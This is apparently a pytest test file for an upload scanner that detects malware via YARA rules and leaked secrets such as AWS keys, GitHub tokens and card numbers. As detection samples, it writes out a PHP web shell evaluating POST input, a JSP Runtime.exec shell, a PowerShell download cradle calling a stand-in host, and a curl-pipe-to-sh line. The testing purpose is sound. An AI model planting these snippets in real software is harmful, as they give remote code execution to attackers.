"""The upload scanner (scanner/): what it finds, what it does not, and that it
never repeats a secret it found.

Samples that look like real secrets or the EICAR file are put together here,
at run time, from pieces: no file in the repository is one (gitleaks and
antivirus programs would rightly complain).
"""
import json
import os

import pytest

yara = pytest.importorskip("yara")

from scanner import engine                                   # noqa: E402
from scanner.engine import BLOCK, OVERLAP, Scanner, load_rules, luhn_ok   # noqa: E402

EICAR = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR" + b"-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
AWS_KEY_ID = b"AKIA" + b"Q7XK2MZ4WB9TRL3D"
AWS_SECRET = b"wJalrXUtnFEMI/K7MDENG/" + b"bPxRfiCYzQ8Hk2Lp9T"          # 40 characters
GITHUB_TOKEN = b"ghp_" + b"a1B2c3D4e5F6g7H8i9J0" + b"k1L2m3N4o5P6q7R8"   # 36 after the prefix
PEM_HEADER = b"-----BEGIN " + b"RSA PRIVATE KEY-----"
VISA_OK = b"4111 1111 1111 1111"            # the standard test number: passes Luhn
VISA_BAD = b"4111 1111 1111 1112"


@pytest.fixture(scope="module")
def scanner():
    return Scanner()


def kinds(result):
    return sorted(f.get("kind") or f.get("rule") for f in result.findings)


# --- malware (YARA) -----------------------------------------------------------

class TestMalware:
    def test_the_eicar_test_file_is_infected(self, scanner):
        result = scanner.scan_bytes(EICAR)
        assert result.verdict == "infected"
        assert result.findings == [{"type": "malware", "rule": "EICAR_Test_File",
                                    "description": "EICAR antivirus test file", "severity": "test"}]

    def test_eicar_inside_a_larger_file_and_across_a_block_boundary(self, scanner):
        data = b"a" * (BLOCK - 30) + EICAR + b"b" * 1000          # straddles the first 1 MB
        assert scanner.scan_bytes(data).verdict == "infected"

    def test_a_php_web_shell(self, scanner):
        assert kinds(scanner.scan_bytes(b"<?php @eval($_POST['cmd']); ?>")) == ["PHP_Webshell_Eval_Request"]
        assert kinds(scanner.scan_bytes(b"<?php eval(base64_decode('ZWNobyAx')); ?>")) == ["PHP_Webshell_Eval_Request"]

    def test_ordinary_php_is_clean(self, scanner):
        assert scanner.scan_bytes(b"<?php echo htmlspecialchars($_GET['q']); ?>").verdict == "clean"

    def test_a_powershell_download_cradle(self, scanner):
        cradle = b"IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a.ps1')"
        assert kinds(scanner.scan_bytes(cradle)) == ["PowerShell_Download_Cradle"]

    def test_a_jsp_web_shell(self, scanner):
        jsp = b'<% Runtime.getRuntime().exec(request.getParameter("c")); %>'
        assert kinds(scanner.scan_bytes(jsp)) == ["JSP_Webshell_Runtime_Exec"]

    def test_install_instructions_are_not_malware(self, scanner):
        readme = b"Install it with:\n\n    curl -fsSL https://example.invalid/install.sh | sh\n"
        assert scanner.scan_bytes(readme).verdict == "clean"

    def test_every_rule_says_what_it_finds(self):
        rules, _ = load_rules()
        for rule in rules:
            assert rule.meta.get("description") and rule.meta.get("severity"), rule.identifier


# --- secrets ------------------------------------------------------------------

class TestSecrets:
    def test_a_private_key(self, scanner):
        result = scanner.scan_bytes(b"config\n" + PEM_HEADER + b"\nMIIEow...\n")
        assert result.verdict == "sensitive"
        (finding,) = result.findings
        assert finding["kind"] == "private_key" and finding["offset"] == 7 and "hint" not in finding

    def test_aws_keys(self, scanner):
        text = b"[default]\naws_access_key_id = " + AWS_KEY_ID + b"\naws_secret_access_key = " + AWS_SECRET + b"\n"
        result = scanner.scan_bytes(text)
        assert result.verdict == "sensitive"
        assert kinds(result) == ["aws_access_key_id", "aws_secret_access_key"]

    def test_a_github_token(self, scanner):
        assert kinds(scanner.scan_bytes(b"token: " + GITHUB_TOKEN)) == ["github_token"]

    def test_a_card_number_that_passes_luhn(self, scanner):
        result = scanner.scan_bytes(b"card: " + VISA_OK + b", exp 12/29")
        (finding,) = result.findings
        assert finding["kind"] == "card_number" and finding["hint"] == "visa …1111"

    def test_numbers_that_are_not_cards_are_not_reported(self, scanner):
        for text in (VISA_BAD,                          # fails Luhn
                     b"order 1234567890123456",          # no card brand starts with 1
                     b"call +91 98765 43210 now",        # a phone number
                     b"isbn 978-3-16-148410-0"):
            assert scanner.scan_bytes(text).verdict == "clean", text

    def test_luhn(self):
        assert luhn_ok("4111111111111111") and luhn_ok("378282246310005")
        assert not luhn_ok("4111111111111112")

    def test_a_secret_split_across_two_blocks_is_found_once(self, scanner):
        data = b"x" * (BLOCK - 10) + AWS_KEY_ID + b" " * 100
        (finding,) = scanner.scan_bytes(data).findings
        assert finding["offset"] == BLOCK - 10

    def test_findings_never_contain_the_secret(self, scanner):
        text = b" ".join([AWS_KEY_ID, b"aws_secret_access_key=" + AWS_SECRET, GITHUB_TOKEN, VISA_OK, PEM_HEADER])
        answer = json.dumps(scanner.scan_bytes(text).as_dict(), ensure_ascii=False)
        assert len(AWS_SECRET) == 40 and len(GITHUB_TOKEN) == 40
        for secret in (AWS_KEY_ID, AWS_SECRET, GITHUB_TOKEN, b"4111111111111111", VISA_OK):
            assert secret.decode() not in answer
        assert "AKIA…RL3D" in answer                      # a hint, enough for the owner to find it

    def test_findings_per_kind_are_capped(self, scanner):
        text = b"\n".join(b"key " + AWS_KEY_ID for _ in range(100))
        assert len(scanner.scan_bytes(text).findings) == engine.MAX_FINDINGS


# --- verdicts and streaming ----------------------------------------------------

class TestVerdicts:
    def test_plain_text_is_clean(self, scanner):
        text = b"Meeting notes: ship the release on Friday.\n" * 1000
        assert scanner.scan_bytes(text).as_dict() == {"verdict": "clean", "findings": [], "bytes": len(text)}

    def test_malware_wins_over_secrets(self, scanner):
        assert scanner.scan_bytes(AWS_KEY_ID + b"\n" + EICAR).verdict == "infected"

    def test_the_result_is_the_same_however_the_bytes_arrive(self, scanner):
        data = b"z" * (BLOCK + 500) + EICAR + b"y" * OVERLAP + AWS_KEY_ID + b"w" * 3000
        whole = scanner.scan_bytes(data).as_dict()
        pieces = [data[i:i + 65537] for i in range(0, len(data), 65537)]
        assert scanner.scan_stream(iter(pieces)).as_dict() == whole
        assert whole["bytes"] == len(data)

    def test_an_empty_file_is_clean(self, scanner):
        assert scanner.scan_bytes(b"").as_dict() == {"verdict": "clean", "findings": [], "bytes": 0}

    def test_the_rules_fingerprint_changes_with_the_rules(self, tmp_path):
        (tmp_path / "a.yar").write_text('rule A { strings: $a = "aaa" condition: $a }')
        _, first = load_rules(str(tmp_path))
        (tmp_path / "a.yar").write_text('rule A { strings: $a = "aab" condition: $a }')
        _, second = load_rules(str(tmp_path))
        assert first != second and len(first) == 12

    def test_no_rules_is_an_error(self, tmp_path):
        with pytest.raises(ValueError):
            load_rules(str(tmp_path))


# --- the HTTP API ---------------------------------------------------------------

@pytest.fixture(scope="module")
def api():
    from scanner import server
    return server.app.test_client(), server


class TestApi:
    def test_scan(self, api):
        client, _ = api
        r = client.post("/scan?object_id=o1&name=e.txt", data=EICAR)
        assert r.status_code == 200
        body = r.get_json()
        assert body["verdict"] == "infected" and body["bytes"] == len(EICAR)
        assert len(body["rules"]) == 12 and body["duration_ms"] >= 0

    def test_too_large_is_413(self, api, monkeypatch):
        client, server = api
        monkeypatch.setattr(server, "MAX_BYTES", 10)
        r = client.post("/scan", data=b"x" * 11)
        assert r.status_code == 413 and "Too large" in r.get_json()["error"]

    def test_health_lists_the_rules(self, api):
        client, _ = api
        body = client.get("/health").get_json()
        assert body["status"] == "ok"
        assert "EICAR_Test_File" in body["rules"] and len(body["rules_version"]) == 12

    def test_version(self, api):
        client, _ = api
        assert client.get("/version").get_json()["service"] == "scanner"


def test_the_rule_files_hold_no_complete_eicar_file():
    for name in os.listdir(engine.RULES_DIR):
        with open(os.path.join(engine.RULES_DIR, name), "rb") as f:
            assert EICAR not in f.read()
